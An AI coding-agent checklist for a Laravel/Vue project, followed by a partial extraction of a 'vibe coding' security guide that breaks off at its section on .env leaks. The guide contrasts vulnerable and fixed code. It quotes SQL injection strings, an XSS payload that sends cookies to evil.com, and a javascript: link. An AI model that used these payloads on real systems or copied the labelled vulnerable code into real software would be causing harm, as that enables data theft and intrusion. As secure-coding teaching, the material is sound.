# Vibe Coding: From Demo to Production

> The source focuses on React + Node/Express + PostgreSQL. Its
> engineering principles are broadly useful, but its sample code is
> stack-specific. This user's existing application stack is Laravel +
> Vue + Inertia: **do not copy Express/React/PostgreSQL snippets
> literally**. Translate each requirement into Laravel, PHP, Vue,
> Inertia, and the project's actual database/cache/queue infrastructure.

## Instructions for OpenCode

Use this document as a mandatory engineering checklist when planning,
implementing, reviewing, debugging, refactoring, or preparing a release.

1.  Inspect the existing repository, architecture, conventions,
    installed packages, routes, models, migrations, policies,
    middleware, tests, and deployment configuration before changing
    anything.
2.  Preserve the existing Laravel + Vue + Inertia architecture unless
    the user explicitly approves an architectural change. Do not
    introduce Node/Express/React patterns from the source PDF into this
    project.
3.  For every feature, identify its data model, authorization rules,
    validation rules, failure states, performance impact, tests, logging
    needs, and rollback/migration impact before coding.
4.  Treat all browser-side state and code as user-controlled. Enforce
    authentication, authorization, ownership, validation, and business
    rules on the server.
5.  Make small, reviewable changes. Explain the plan, edit only the
    necessary files, inspect the complete diff, run relevant tests and
    static checks, and report exactly what passed or failed.
6.  Never claim a task is complete merely because the page renders or
    the happy path works. Test unauthorized access, invalid input,
    cross-user access, edge cases, errors, concurrency where relevant,
    and realistic data volumes.
7.  Never silently weaken security, remove tests, bypass policies,
    disable validation, expose secrets, or run destructive
    production/database commands.
8.  Before adding a dependency, verify that it is real, maintained,
    compatible with the project's PHP/Laravel/Vue versions, and
    necessary. Prefer existing project packages and framework features.
9.  For database changes, inspect existing schema and data. Use safe,
    reversible migrations where possible; do not drop/rename columns or
    delete data without an explicit reviewed plan and backup.
10. If a requirement is ambiguous or a change is risky, stop and ask one
    focused question rather than inventing business rules.

### Required response format for implementation tasks

-   **Repository findings:** relevant existing architecture and
    conventions.
-   **Plan:** small ordered steps and risks.
-   **Implementation:** files changed and why.
-   **Security review:** authentication, authorization, ownership,
    validation, secrets, injection, XSS/CSRF, rate limits.
-   **Data/performance review:** query count, indexes, pagination,
    caching, large-data behavior.
-   **Tests executed:** exact commands and outcomes; distinguish not-run
    from passed.
-   **Diff review:** summarize important changes and any remaining
    concerns.
-   **Release/rollback notes:** migrations, backups, feature flags,
    deployment compatibility.

## Project-stack translation guide

  -----------------------------------------------------------------------
  Source PDF concept                  Apply in Laravel + Vue + Inertia
  ----------------------------------- -----------------------------------
  Express route authentication        Laravel route middleware, guards,
                                      authentication

  Express role middleware             Laravel Gates, Policies,
                                      middleware, permission system
                                      already installed

  IDOR ownership condition            Laravel Policies / scoped Eloquent
                                      queries; verify ownership for every
                                      read, update, delete, download,
                                      export and nested resource

  Zod validation                      Laravel Form Requests / Validator;
                                      client validation is UX only

  Parameterized `pg` query            Eloquent/query builder bindings;
                                      avoid unsafe raw SQL and validate
                                      allowlisted identifiers

  httpOnly JWT cookie                 Prefer Laravel's existing
                                      session/authentication approach;
                                      secure, httpOnly, SameSite cookies
                                      and CSRF protection

  React XSS prevention                Vue's normal text interpolation;
                                      avoid `v-html` unless content is
                                      sanitized with a maintained
                                      sanitizer

  Express CORS                        Laravel CORS configuration with
                                      exact trusted origins; avoid
                                      wildcard origins with credentials

  Helmet headers                      Appropriate Laravel/web-server
                                      security headers and CSP
                                      configuration

  npm audit / Dependabot              Composer audit, `composer.lock`,
                                      trusted Composer packages,
                                      Dependabot or equivalent; also
                                      audit npm dependencies

  PostgreSQL schema/migrations        Existing database engine, Laravel
                                      migrations, constraints, indexes,
                                      foreign keys

  N+1 query prevention                Eloquent eager loading (`with`),
                                      query count inspection, avoid
                                      lazy-loading loops

  Redis cache                         Laravel Cache; cache keys must
                                      include tenant/user scope when data
                                      is private

  Express global error handler        Laravel exception handling; safe
                                      user-facing errors, detailed
                                      private logs

  Pino/Sentry                         Existing Laravel logging/monitoring
                                      stack; redact secrets and personal
                                      data

  pg_dump/PITR                        Database-specific automated backups
                                      and tested restore procedure

  React tests                         PHPUnit/Pest, Laravel feature
                                      tests, Vue component tests,
                                      browser/E2E tests as appropriate
  -----------------------------------------------------------------------

------------------------------------------------------------------------

## Working checklist for every feature

### Before coding

-   [ ] Read the relevant code and project documentation; do not assume
    file paths or architecture.
-   [ ] Identify affected routes, controllers/actions, services, models,
    policies, requests, Vue pages/components, jobs, events and
    migrations.
-   [ ] Identify who can perform each action and which records they may
    access.
-   [ ] Define valid input, limits, defaults, empty states and expected
    error responses.
-   [ ] Consider duplicate submissions, retries, concurrent updates and
    partial failures.
-   [ ] Estimate data volume and query patterns; plan pagination and
    indexes.
-   [ ] Identify external services, secrets, cost limits, timeouts and
    rate limits.
-   [ ] Define tests before implementation.

### Security

-   [ ] No private API keys, database credentials, signing secrets or
    service tokens in Vue/browser bundles, HTML, source maps, local
    storage or client-visible configuration.
-   [ ] All non-public routes require server-side authentication.
-   [ ] Every privileged action has server-side role/permission
    authorization.
-   [ ] Every record operation verifies tenant/user ownership or an
    explicit sharing permission.
-   [ ] Never trust user IDs, role names, ownership fields, prices,
    permissions or other protected fields supplied by the browser.
-   [ ] Use parameterized queries / safe ORM bindings; allowlist dynamic
    sort columns and identifiers.
-   [ ] Validate and normalize all server-side input, including route
    parameters, query strings, uploaded files and nested payloads.
-   [ ] Use safe output rendering; sanitize HTML if rich HTML is
    genuinely required; validate URL schemes.
-   [ ] Passwords use a modern password-hashing mechanism (Laravel Hash
    / Argon2id or bcrypt); reset tokens are random, stored hashed,
    single-use and expiring.
-   [ ] Sessions/cookies use secure, httpOnly and appropriate SameSite
    settings; retain CSRF protection for state-changing browser
    requests.
-   [ ] CORS permits only intended origins; do not combine wildcard
    origins with credentialed requests.
-   [ ] Secrets are excluded from Git; leaked credentials are rotated,
    not merely deleted from the latest commit.
-   [ ] Rate-limit login, registration, password reset, OTP, expensive
    search, file processing, email/SMS and AI/API-cost endpoints.
-   [ ] Uploads enforce size, type/content, storage and access controls;
    never trust file extensions alone.
-   [ ] Security headers and HTTPS are configured for production.
-   [ ] Dependencies are verified, locked and audited; investigate
    high/critical vulnerabilities.

### Backend, database and scale

-   [ ] Schema has appropriate NOT NULL, UNIQUE, foreign-key and CHECK
    constraints.
-   [ ] Relationships and deletion behavior (cascade, set null,
    restrict, soft delete) are deliberate.
-   [ ] Migrations are version-controlled, reviewed, safe for existing
    data and reversible where feasible.
-   [ ] Avoid N+1 queries; eager-load or batch related data.
-   [ ] Every list endpoint uses bounded pagination; do not return
    unbounded tables.
-   [ ] Use cursor/keyset pagination for very large or frequently
    changing lists where appropriate.
-   [ ] Index columns used frequently for filtering, joins and sorting;
    verify with query plans rather than indexing everything.
-   [ ] Avoid expensive work inside request cycles when jobs/queues are
    appropriate.
-   [ ] Cache only where useful; define TTL/invalidation and include
    tenant/user identity in private cache keys.
-   [ ] Application remains usable if optional cache infrastructure is
    unavailable.
-   [ ] Centralized exception handling returns safe messages and never
    leaks stack traces, SQL, file paths or secrets.
-   [ ] Set database, HTTP and external-service timeouts; handle retries
    carefully and make operations idempotent where needed.
-   [ ] Logs are structured and useful, but redact passwords, tokens,
    cookies, API keys and sensitive payloads.
-   [ ] Error tracking and uptime/health monitoring are configured.
-   [ ] Automated backups are enabled, stored separately from the
    application host and periodically restored in a test environment.
-   [ ] Know the recovery point objective (RPO) and recovery time
    objective (RTO).
-   [ ] Have a deployment rollback plan; use backward-compatible
    migrations and feature flags for risky changes.

### Code quality and delivery

-   [ ] Business logic follows the repository's established
    MVC/service/action/repository conventions; avoid giant controllers
    and duplicated logic.
-   [ ] Keep files and methods focused; reuse existing abstractions
    where appropriate without overengineering.
-   [ ] Add tests for authentication, authorization, ownership/IDOR,
    validation, main user flows, errors and regressions.
-   [ ] Run the relevant test suite, formatters, linters, static
    analysis and dependency audits.
-   [ ] Inspect the complete diff after every AI-generated change.
-   [ ] Do not accept unrelated formatting churn or unexplained
    architectural changes.
-   [ ] Commit small logical changes with clear messages.
-   [ ] Ensure CI passes before release.
-   [ ] Confirm you can explain the changed code and its security
    implications without relying on the AI.

## Release gate

Do not mark a release ready until every applicable security-critical
item is checked, tests are green, backups/restore are verified, and the
rollback procedure is known. If an item cannot be verified, report it as
**NOT VERIFIED** rather than assuming it is safe.

------------------------------------------------------------------------

## Source PDF contents

The following appendix preserves the complete extracted text of the
supplied PDF, organized by its original 65 pages. It includes the
source's explanations, code examples, Q&A and original pre-launch
checklist. The source examples use React + Node/Express + PostgreSQL and
must be translated to this repository's Laravel + Vue + Inertia stack as
described above.

### Source PDF --- page 1

Why do AI-built apps break in production? VIBE CODING From demo to
production

          20 mistakes + fixes + code + Q&A

                React + Node/Express + Postgres · Simple English, read once, use in every
                                                    project


                            Part 1    The problem + sample app
                            Part 2    Security (10 mistakes)
                            Part 3    Backend + scale (6 mistakes)
                            Part 4    Code quality (4 mistakes)
                            Part 5    Safe vibe coding workflow
                            Part 6    Q&A (25 questions)
                                      Recap + pre-launch checklist


                                

### Source PDF --- page 2

00 · CONTENTS What is inside

01 The problem: the demo works, production 13 No database schema
planning breaks 14 N+1 queries + missing indexes 02 Sample app + map of
the 20 mistakes 15 No caching

PART 2 · SECURITY 16 No error handling 03 API keys in the frontend 17 No
logs or monitoring 04 Missing auth and role checks 18 No backups or
rollback 05 SQL injection PART 4 · CODE 06 XSS (cross-site scripting) 19
No tests 07 Passwords not hashed 20 No code structure 08 CORS \* (all
origins open) 21 Prompt fixes create new bugs 09 .env pushed to GitHub
22 Can't debug your own code 10 No rate limiting PART 5 + 6 11 IDOR:
other users' data 23 Safe vibe coding workflow + security 12 Outdated or
fake npm packages prompt

12+ Bonus: input validation + security headers 24 Q&A: 25 questions

PART 3 · BACKEND + SCALE 25 Recap + pre-launch checklist

How to read this: every mistake follows the same format: what happens →
the AI's code (❌) → the fix (✅) → 🔍 a 1-minute test. Read Part 1
first, then jump to the points that apply to your app. Print the
checklist on the last page and tick it before every launch.

### Source PDF --- page 3

01 · THE PROBLEM The demo works, production breaks

Vibe coding means you tell an AI tool (Cursor, Claude, Copilot, Bolt,
Lovable) "build me a notes app with login" in plain language, and it
writes all the code. You don't read the code line by line. You run it,
it works, you ship it.

Nothing is wrong with that. For prototypes, side projects and testing
ideas, it is a superpower. The problem starts when the same code meets
real users.

Demo vs production

              Demo (your laptop)          Production (the real world)

Users Only you Thousands, and some are attackers

Input You type correct data People send wrong, strange and malicious
data

Data 10 rows 1 million rows

Network localhost, 1 ms Slow mobile, timeouts, retries

Failure Just restart it Data loss means lost users and lost money

Secrets Safe on your laptop Leaked in the bundle, on GitHub, in logs

Why does AI write code like this?

     It focuses on the happy path. You asked for login, so it built login. You didn't ask for protection against

brute force, so it didn't build that.

     It gives the shortest working answer. "It runs" is the goal. Security and edge cases are extra code
    that you don't see in a demo.

     It learned from tutorials. Many tutorials online are insecure themselves ( cors({ origin: '*' }) , SQL
    built from strings). The AI repeats those patterns.

     It has no context. It doesn't know how many users you will have, which data is sensitive, or where you
    will deploy.

You don't review it. The biggest reason: code accepted without reading
the diff goes straight to production.

The real danger: AI code looks confident. Clean names, comments,
everything. So it feels correct. But "looks clean" and "is safe" are two
different things.

What happens in the real world? (very common stories)

An OpenAI key was in the frontend → someone pulled it from the bundle →
a huge bill overnight. A Supabase/Firebase app had no row-level rules →
the whole users table was public. The login had no rate limit → a bot
guessed passwords. A "fix this bug" prompt fixed one bug and created
three new ones → there were no tests, so nobody noticed.

### Source PDF --- page 4

These notes close that gap: build fast with AI, but understand
production yourself.

### Source PDF --- page 5

02 · SAMPLE APP One app, all the mistakes

We will use one example app through all the notes, so the code connects:
"NoteNest", a notes app where users sign up, log in, write notes, and
ask AI to summarize a note.

Stack

Frontend: React (Vite) → runs in the browser Backend: Node.js + Express
→ the API server

Database: PostgreSQL (the pg library)

Cache (Part 3): Redis

    AI: OpenAI / Claude API (called from the backend)


      Browser (React)                    Server (Express)                 Data
    ┌──────────────────┐   HTTPS    ┌──────────────────────┐        ┌──────────────┐
    │ Login / Notes UI │ ─────────► │ /api/auth            │ ─────► │ PostgreSQL   │
    │ fetch('/api/..') │ ◄───────── │ /api/notes           │ ◄───── │ users, notes │
    │ NO secrets here  │   JSON     │ /api/ai/summary      │        └──────────────┘
    └──────────────────┘            │  - auth middleware   │        ┌──────────────┐
                                    │  - rate limit        │ ─────► │ Redis cache  │
                                    │  - validation        │        └──────────────┘
                                    │  - error handler     │        ┌──────────────┐
                                    │  - secrets in env    │ ─────► │ OpenAI API   │
                                    └──────────────────────┘        └──────────────┘

Golden rule: everything in the browser (the JS bundle, localStorage, the
network tab) belongs to the user. The user can read it and change it. So
every security check must happen on the server. React is only the UI.

Folder structure (starting point)

notenest/ ├── client/ \# React (Vite) │ ├── src/ │ │ ├── api/ \# fetch
wrappers │ │ ├── pages/ \# Login, Notes, NoteView │ │ └── components/ │
└── .env \# only public values like VITE_API_URL └── server/ \# Node +
Express ├── src/ │ ├── routes/ \# auth.js, notes.js, ai.js │ ├──
middleware/ \# auth, rateLimit, errorHandler │ ├── services/ \# business
logic │ ├── db/ \# pool.js, migrations/ │ └── app.js ├── .env \#
DATABASE_URL, JWT_SECRET, OPENAI_API_KEY └── .env.example \# same keys
without values, goes to GitHub

### Source PDF --- page 6

02 · MAP Map of the 20 mistakes

Every mistake lives on a layer. This map shows where attackers get in
and where the app falls over.

🔐 SECURITY · 10 ⚙️ BACKEND · 6 🧠 CODE · 4

03 API keys in frontend 13 No schema planning 19 No tests

04 No auth / role checks 14 N+1 + no indexes 20 No structure

05 SQL injection 15 No caching 21 Prompt fix = new bugs

06 XSS 16 No error handling 22 Can't debug

07 Passwords not hashed 17 No logs / monitoring

08 CORS \* 18 No backups / rollback

09 .env on GitHub

10 No rate limit

11 IDOR

12 Bad npm packages

What to check on each layer

Layer What to check Points

Browser (React) No secrets, safe HTML rendering 03, 06

Network / edge CORS, rate limits, HTTPS, headers 08, 10, 12+

API (Express) Auth, roles, ownership, validation, errors 04, 11, 12+, 16

Database Parameterized queries, hashing, schema, indexes 05, 07, 13, 14

Infra / ops Secrets, dependencies, logs, backups, cache 09, 12, 15, 17,
18

Process Tests, structure, prompts, debugging 19-22

Priority: what to fix first?

Short on time? Go in this order. First fix what costs you money or data:

1.  03 API keys + 09 .env leaks: direct bills and account takeover

2.  04 Auth + 11 IDOR: other users' data

3.  05 SQL injection + 07 password hashing: the whole database leaks

4.  10 Rate limiting: bots, brute force, AI bills

5.  18 Backups: one bad query and everything is gone

6.  Everything else: performance, quality, maintainability

Good news: most fixes are 5 to 20 lines. The code is not hard. You just
need to know that you have to do it. Every point below has the exact
code.

### Source PDF --- page 7

PART 2 Security

10 mistakes that cost you money and data

03 API keys · 04 Auth · 05 SQL injection · 06 XSS · 07 Password hashing
· 08 CORS · 09 .env leak · 10 Rate limit · 11 IDOR · 12 npm packages ·
Bonus: validation + headers

### Source PDF --- page 8

03 · SECURITY API keys in the frontend

What happens

You asked for "an AI summary of the note". The AI called OpenAI directly
from React and put the key in .env as VITE_OPENAI_KEY . It worked on
your laptop.

The problem: Vite variables (and NEXT_PUBLIC\_ variables in Next.js) are
copied into the JS bundle at build time. Any user can open DevTools →
Sources and read the key. Bots scan GitHub and live websites for sk- all
the time.

❌ The AI's code (client/src/api/ai.js)

// This key ships to the browser. Anyone can copy it. export async
function summarize(text) { const res = await
fetch("https://api.openai.com/v1/chat/completions", { method: "POST",
headers: { "Content-Type": "application/json", Authorization:
`Bearer ${import.meta.env.VITE_OPENAI_KEY}`, }, body: JSON.stringify({
model: "gpt-4o-mini", messages: \[{ role: "user", content:
`Summarize: ${text}` }\], }), }); return (await
res.json()).choices\[0\].message.content; }

Fix: a backend proxy route

Browser → your server → OpenAI. The key lives only in the server's
environment. Your server can also check: is the user logged in? Did they
hit their limit? Is the text too long?

✅ server/src/routes/ai.js

import express from "express"; import { requireAuth } from
"../middleware/auth.js"; import { aiLimiter } from
"../middleware/rateLimit.js";

const router = express.Router();

router.post("/summary", requireAuth, aiLimiter, async (req, res, next)
=\> { try { const text = String(req.body.text ?? ""); if (!text \|\|
text.length \> 8000) { return res.status(400).json({ error:"Text must be
1-8000 characters" }); } const r = await
fetch("https://api.openai.com/v1/chat/completions", { method: "POST",
headers: { "Content-Type": "application/json", Authorization:
`Bearer ${process.env.OPENAI_API_KEY}`, // server only }, body:
JSON.stringify({ model: "gpt-4o-mini", max_tokens: 300, // cost control
messages: \[{ role: "user", content: `Summarize in 3 lines:\n${text}`
}\], }), });

### Source PDF --- page 9

if (!r.ok) throw new Error(`OpenAI error ${r.status}`); const data =
await r.json(); res.json({ summary: data.choices\[0\].message.content
}); } catch (err) { next(err); // global error handler (point 16) } });

export default router;

✅ client/src/api/ai.js

export async function summarize(text) { const res = await
fetch("/api/ai/summary", { method: "POST", credentials: "include", //
sends the auth cookie headers: { "Content-Type": "application/json" },
body: JSON.stringify({ text }), }); if (!res.ok) throw new Error("Could
not create the summary"); return (await res.json()).summary; }

Remember

The frontend .env may hold only public values: the API base URL, a
public analytics ID, a Stripe publishable key ( pk\_ ). Never a secret
key ( sk\_ ).

      "I'll obfuscate the key / base64 it" does not work. If the browser needs the key, the user can get it too.

Set a spending limit and usage alerts in the provider dashboard. If a
key leaks, the damage stays small.

Key leaked? Revoke it right away and create a new one. Removing it from
the code is not enough (point 09).

🔍 1-minute test: open your production site → DevTools → Sources →
Ctrl+Shift+F → search for sk- , key , secret , Bearer . In the Network
tab, check: does any request go straight to api.openai.com or another
third party?

### Source PDF --- page 10

04 · SECURITY Missing auth and role checks

What happens

The AI built a login page. In React it added if (!user)
navigate("/login") , and the admin button only shows for admins. The app
looks secure.

But the API routes have no checks. An attacker doesn't use your UI at
all. They hit DELETE /api/notes/5 or GET /api/admin/users directly with
Postman or curl. Your React redirect doesn't exist there.

Rule: frontend checks are UX (showing the right screen). Backend checks
are security. You need both, but only the backend one protects you.

❌ The AI's code

// Anyone, without logging in, can delete anyone's data
app.delete("/api/notes/:id", async (req, res) =\> { await
pool.query("DELETE FROM notes WHERE id = \$1", \[req.params.id\]);
res.json({ ok: true }); });

app.get("/api/admin/users", async (req, res) =\> { const { rows } =
await pool.query("SELECT \* FROM users"); // includes password_hash!
res.json(rows); });

Fix part 1: issue a token at login, in an httpOnly cookie

If you keep the token in localStorage , any XSS bug (point 06) can steal
it. JavaScript cannot read an httpOnly cookie at all.

✅ server/src/routes/auth.js (login)

import bcrypt from "bcrypt"; import jwt from "jsonwebtoken";

const DUMMY_HASH = await bcrypt.hash("not-a-real-password", 12); // made
once at startup

router.post("/login", loginLimiter, async (req, res, next) =\> { try {
const { email, password } = req.body; const { rows } = await pool.query(
"SELECT id, password_hash, role FROM users WHERE email = \$1",
\[String(email).toLowerCase()\] ); const user = rows\[0\]; // always run
bcrypt, so the response time doesn't reveal which emails exist const ok
= await bcrypt.compare(String(password), user?.password_hash ??
DUMMY_HASH); if (!user \|\| !ok) return res.status(401).json({ error:
"Wrong email or password" });

       const token = jwt.sign({ sub: user.id, role: user.role }, process.env.JWT_SECRET, {
         expiresIn: "1h",
       });
       res.cookie("token", token, {
         httpOnly: true,                                   // JS cannot read it
         secure: process.env.NODE_ENV === "production",    // HTTPS only
         sameSite: "lax",                                  // basic CSRF protection
         maxAge: 60 * 60 * 1000,

### Source PDF --- page 11

}); res.json({ id: user.id, role: user.role }); } catch (err) {
next(err); } });

Note: keep the error message the same ("Wrong email or password"). If
you say "this email does not exist", attackers learn which emails are
registered. The same goes for timing: if bcrypt only runs for real
users, unknown emails answer much faster. That is why we compare against
DUMMY_HASH too.

Fix part 2: auth + role middleware

✅ server/src/middleware/auth.js

import jwt from "jsonwebtoken";

export function requireAuth(req, res, next) { const token =
req.cookies?.token; // needs app.use(cookieParser()) if (!token) return
res.status(401).json({ error: "Please log in" }); try { const payload =
jwt.verify(token, process.env.JWT_SECRET, { algorithms: \["HS256"\], //
pin the algorithm }); req.user = { id: payload.sub, role: payload.role
}; next(); } catch { return res.status(401).json({ error: "Session
expired" }); } }

export function requireRole(...roles) { return (req, res, next) =\> { if
(!req.user \|\| !roles.includes(req.user.role)) { return
res.status(403).json({ error: "You don't have permission" }); } next();
}; }

✅ Use it on the routes

app.use("/api/notes", requireAuth, notesRouter); // once for the whole
router app.get("/api/admin/users", requireAuth, requireRole("admin"),
async (req, res) =\> { const { rows } = await pool.query( "SELECT id,
email, role, created_at FROM users ORDER BY id LIMIT 100" // no
password_hash ); res.json(rows); });

React side (UX only)

function ProtectedRoute({ children }) { const { user, loading } =
useAuth(); // comes from GET /api/auth/me if (loading) return
`<Spinner />`{=html}; if (!user) return
`<Navigate to="/login" replace />`{=html}; return children; }

useAuth() gets the user from GET /api/auth/me (the server verifies the
cookie and answers). Nobody becomes an admin by writing isAdmin = true
in localStorage, because the server reads the role from the

### Source PDF --- page 12

JWT, which is signed with JWT_SECRET .

Checklist

    JWT_SECRET must be long and random (32+ bytes): node -e

"console.log(require('crypto').randomBytes(48).toString('hex'))"

Every route should be protected by default. List public routes (login,
signup, health) explicitly.

Never send password_hash , tokens or internal fields in responses. Avoid
SELECT \* .

401 = not logged in. 403 = logged in but not allowed. Use the right
codes.

On logout, call res.clearCookie("token") . Have a plan to invalidate old
sessions on password change (a token version column).

🔍 1-minute test: log out (or use incognito). In the Network tab,
right-click an API request → "Copy as cURL", remove the cookie and run
it in a terminal. You should get 401. Log in as a normal user and call
an admin API: you should get 403.

### Source PDF --- page 13

05 · SECURITY SQL injection

What happens

The AI built a search feature and pasted the user's text straight into
the SQL string. A user typed this into the search box:

' OR '1'='1

The query became ... WHERE title LIKE '%' OR '1'='1%' → every note of
every user came back. Input like '; DROP TABLE notes; -- can wipe the
whole table.

❌ The AI's code

app.get("/api/notes/search", async (req, res) =\> { const q =
req.query.q; const sql =
`SELECT * FROM notes WHERE user_id = ${req.user.id}                   AND title LIKE '%${q}%'`;
// user input inside the SQL const { rows } = await pool.query(sql);
res.json(rows); });

Fix: parameterized queries

In pg , use \$1, \$2 placeholders and pass the values in a separate
array. The database treats the values as data, never as SQL code, no
matter what the user types.

✅ server/src/routes/notes.js

router.get("/search", async (req, res, next) =\> { try { const q =
String(req.query.q ?? "").slice(0, 100); const { rows } = await
pool.query(
`SELECT id, title, updated_at FROM notes           WHERE user_id = $1 AND title ILIKE $2           ORDER BY updated_at DESC LIMIT 20`,
\[req.user.id, `%${q}%`\] // values passed separately ); res.json(rows);
} catch (err) { next(err); } });

Tricky case: ORDER BY and column names

Placeholders only work for values, not for column or table names. If you
build a feature like ?sort=title , use an allowlist:

const SORTS = { newest: "updated_at DESC", oldest: "updated_at ASC",
title: "title ASC" }; const orderBy = SORTS\[req.query.sort\] ??
SORTS.newest; // unknown value = default const { rows } = await
pool.query(
`SELECT id, title FROM notes WHERE user_id = $1 ORDER BY ${orderBy} LIMIT 20`,
\[req.user.id\] );

\${orderBy} is safe here because the value always comes from our own
list, never from the user.

### Source PDF --- page 14

Remember

ORMs (Prisma, Drizzle, Sequelize) can have the same bug with
\$queryRawUnsafe , sequelize.literal() or raw string templates.

Give the database user minimum permissions. The app user doesn't need
DROP or CREATE . Run migrations with a separate user.

Never send SQL or database errors to the client (point 16). Attackers
use them to learn your table structure.

🔍 1-minute test: type a single quote ' into every search and filter
box. Got a 500 or an SQL error? Then you have string concatenation.
Search your code for query(\` with \${ inside, where user input comes
in.

### Source PDF --- page 15

06 · SECURITY XSS: cross-site scripting

What happens

XSS means an attacker runs their own JavaScript on your site, inside
other users' browsers. Then they can take over the session, read data,
or control the page.

React is safe by default: if you write {note.content} , a
```{=html}
<script>
```
tag shows as text and doesn't run. But when you ask the AI to "support
bold text and links in notes", it often does this:

❌ The AI's code

// note.content holds user HTML:
`<img src=x onerror="fetch('https://evil.com?c='+document.cookie)">`{=html}
function NoteView({ note }) { return \<div dangerouslySetInnerHTML={{
\_\_html: note.content }} /\>; }

// Another common bug: a link supplied by the user
`<a href={note.link}>`{=html}Open`</a>`{=html} // note.link =
"javascript:alert(document.cookie)"

Fix 1: if you must render HTML, sanitize it

npm install dompurify \# in the client

✅ client/src/components/NoteView.jsx

import DOMPurify from "dompurify";

function NoteView({ note }) { const clean =
DOMPurify.sanitize(note.content, { ALLOWED_TAGS: \["b", "i", "em",
"strong", "a", "p", "ul", "ol", "li", "br", "code", "pre"\],
ALLOWED_ATTR: \["href"\], }); return \<div className="note-body"
dangerouslySetInnerHTML={{ \_\_html: clean }} /\>; }

A better option: accept Markdown from users and render it with
react-markdown . By default it doesn't render raw HTML.

Fix 2: validate links

function SafeLink({ href, children }) { let ok = false; try { ok =
\["http:", "https:", "mailto:"\].includes(new URL(href).protocol); }
catch {} return ok ?
`<a href={href} target="_blank" rel="noopener noreferrer">`{=html}{children}`</a>`{=html}
: {children}; }

Fix 3: a CSP header (the second wall)

Content-Security-Policy tells the browser to run only scripts from your
own domain. If an XSS bug slips through, inline scripts are still
blocked. In Express, use helmet (more in point 12+):

### Source PDF --- page 16

import helmet from "helmet"; app.use(helmet({ contentSecurityPolicy: {
directives: { defaultSrc: \["'self'"\], scriptSrc: \["'self'"\], //
blocks inline
```{=html}
<script>
```
and eval imgSrc: \["'self'", "data:", "https:"\], connectSrc:
\["'self'"\], }, }, }));

Remember

    Validate length and type on the server too. Sanitize at render time (on the client), because that is

where the context is known.

Keep the auth token in an httpOnly cookie (point 04), so even an XSS bug
can't read it directly.

Search your code for patterns like eval() , new Function() and innerHTML
= .

🔍 1-minute test: put `<img src=x onerror=alert(1)>`{=html} in a note or
comment, save, and reload the page. An alert popped up? You have XSS.
Search the code for dangerouslySetInnerHTML : is DOMPurify used
everywhere?

### Source PDF --- page 17

07 · SECURITY Passwords not hashed

What happens

At signup, the AI saved the password as plain text, or as md5(password)
/ sha256(password) . One day the database leaks (SQL injection, a bad
backup, an insider) → every password is readable. And people reuse the
same password for Gmail and their bank.

Why are MD5 and SHA-256 wrong? They are fast hashes. A GPU can try
billions of guesses per second. Passwords need a slow hash.

❌ The AI's code

app.post("/api/signup", async (req, res) =\> { const { email, password }
= req.body; await pool.query("INSERT INTO users (email, password) VALUES
(\$1, \$2)", \[email, password\]); res.json({ ok: true }); }); // or:
crypto.createHash("md5").update(password).digest("hex")

Fix: bcrypt (or argon2)

bcrypt adds a random salt to every password and is slow on purpose. With
a cost factor of 12, one hash takes about 0.2-0.3 seconds: nothing for a
user, but billions of guesses become impossible for an attacker.

✅ server/src/routes/auth.js (signup)

import bcrypt from "bcrypt";

router.post("/signup", signupLimiter, async (req, res, next) =\> { try {
const email = String(req.body.email ?? "").trim().toLowerCase(); const
password = String(req.body.password ??""); // bcrypt only reads the
first 72 BYTES (an emoji is 4 bytes), so check bytes, not characters if
(password.length \< 8 \|\| Buffer.byteLength(password) \> 72) { return
res.status(400).json({ error:"Password must be 8 to 72 bytes long" }); }
const hash = await bcrypt.hash(password, 12); await pool.query( "INSERT
INTO users (email, password_hash) VALUES (\$1, \$2)", \[email, hash\] );
res.status(201).json({ ok: true }); } catch (err) { if (err.code ===
"23505") { // unique violation return res.status(409).json({ error:
"This email is already registered" }); } next(err); } });

At login, use bcrypt.compare(password, user.password_hash) (shown in
point 04). You never decrypt a hash. You compare.

Make password reset secure too

The AI often puts ?email=x or a short number in the reset link. The
right way:

### Source PDF --- page 18

import crypto from "crypto";

const raw = crypto.randomBytes(32).toString("hex"); // goes in the email
const tokenHash = crypto.createHash("sha256").update(raw).digest("hex");
// goes in the DB await pool.query(
`INSERT INTO password_resets (user_id, token_hash, expires_at)       VALUES ($1, $2, now() + interval '30 minutes')`,
\[userId, tokenHash\] ); // Link:
https://notenest.app/reset?token=`<raw>`{=html} // Delete the row after
use. Reject it after it expires.

SHA-256 is fine here because the token itself is 32 random bytes (it
can't be guessed). Slow hashes are only needed for passwords that humans
choose.

🔍 1-minute test: open the database and run SELECT email, password_hash
FROM users LIMIT 3; The hash should look like \$2b$12$... . Plain text
or a 32-character hex string (MD5)? Fix it today and ask users to reset
their passwords.

### Source PDF --- page 19

08 · SECURITY CORS \* (all origins open)

First, what is CORS?

Browsers follow a rule: JavaScript on evil.com cannot read responses
from your api.notenest.app, unless your server sends a header that
allows it. That header is Access-Control-Allow-Origin . This permission
system is called CORS.

When React (localhost:5173) calls the API (localhost:4000), the browser
shows a CORS error. The AI "fixes" it like this:

❌ The AI's code

app.use(cors()); // = Access-Control-Allow-Origin: \* // or even worse:
app.use(cors({ origin: true, credentials: true })); // allows every
origin, with cookies

origin: true, credentials: true means any website can call your API from
a logged-in user's browser and read the response. The user opens
evil.com → their notes are stolen.

Fix: an exact allowlist

✅ server/src/app.js

import cors from "cors";

const ALLOWED = (process.env.CORS_ORIGINS ??
"").split(",").filter(Boolean); // .env:
CORS_ORIGINS=https://notenest.app,https://www.notenest.app // dev:
CORS_ORIGINS=http://localhost:5173

app.use(cors({ origin(origin, cb) { if (!origin) return cb(null, true);
// curl, server-to-server, same-origin if (ALLOWED.includes(origin))
return cb(null, true); return cb(null, false); // no CORS headers → the
browser blocks it }, credentials: true, methods: \["GET", "POST", "PUT",
"PATCH", "DELETE"\], }));

Even simpler: use the Vite dev server proxy, so dev is same-origin too:

// client/vite.config.js export default { server: { proxy: { "/api":
"http://localhost:4000" } } };

In production, serve the React build from the same domain (or reverse
proxy /api ) → you don't need CORS at all.

A common misunderstanding

CORS is not a security feature for your API. It is a browser rule. curl
and Postman ignore CORS. So CORS does not "protect" your API. Auth (04)
and rate limits (10) do that. CORS only stops other websites from
misusing your users' browsers.

### Source PDF --- page 20

🔍 1-minute test: run curl -I -H "Origin: https://evil.com"
https://api.your- app.com/api/notes . If the response has
Access-Control-Allow-Origin: https://evil.com or \* (especially with
Allow-Credentials: true ), you have a problem.

### Source PDF --- page 21

09 · SECURITY .env pushed to GitHub

What happens

The AI created a .env file with DATABASE_URL , JWT_SECRET and
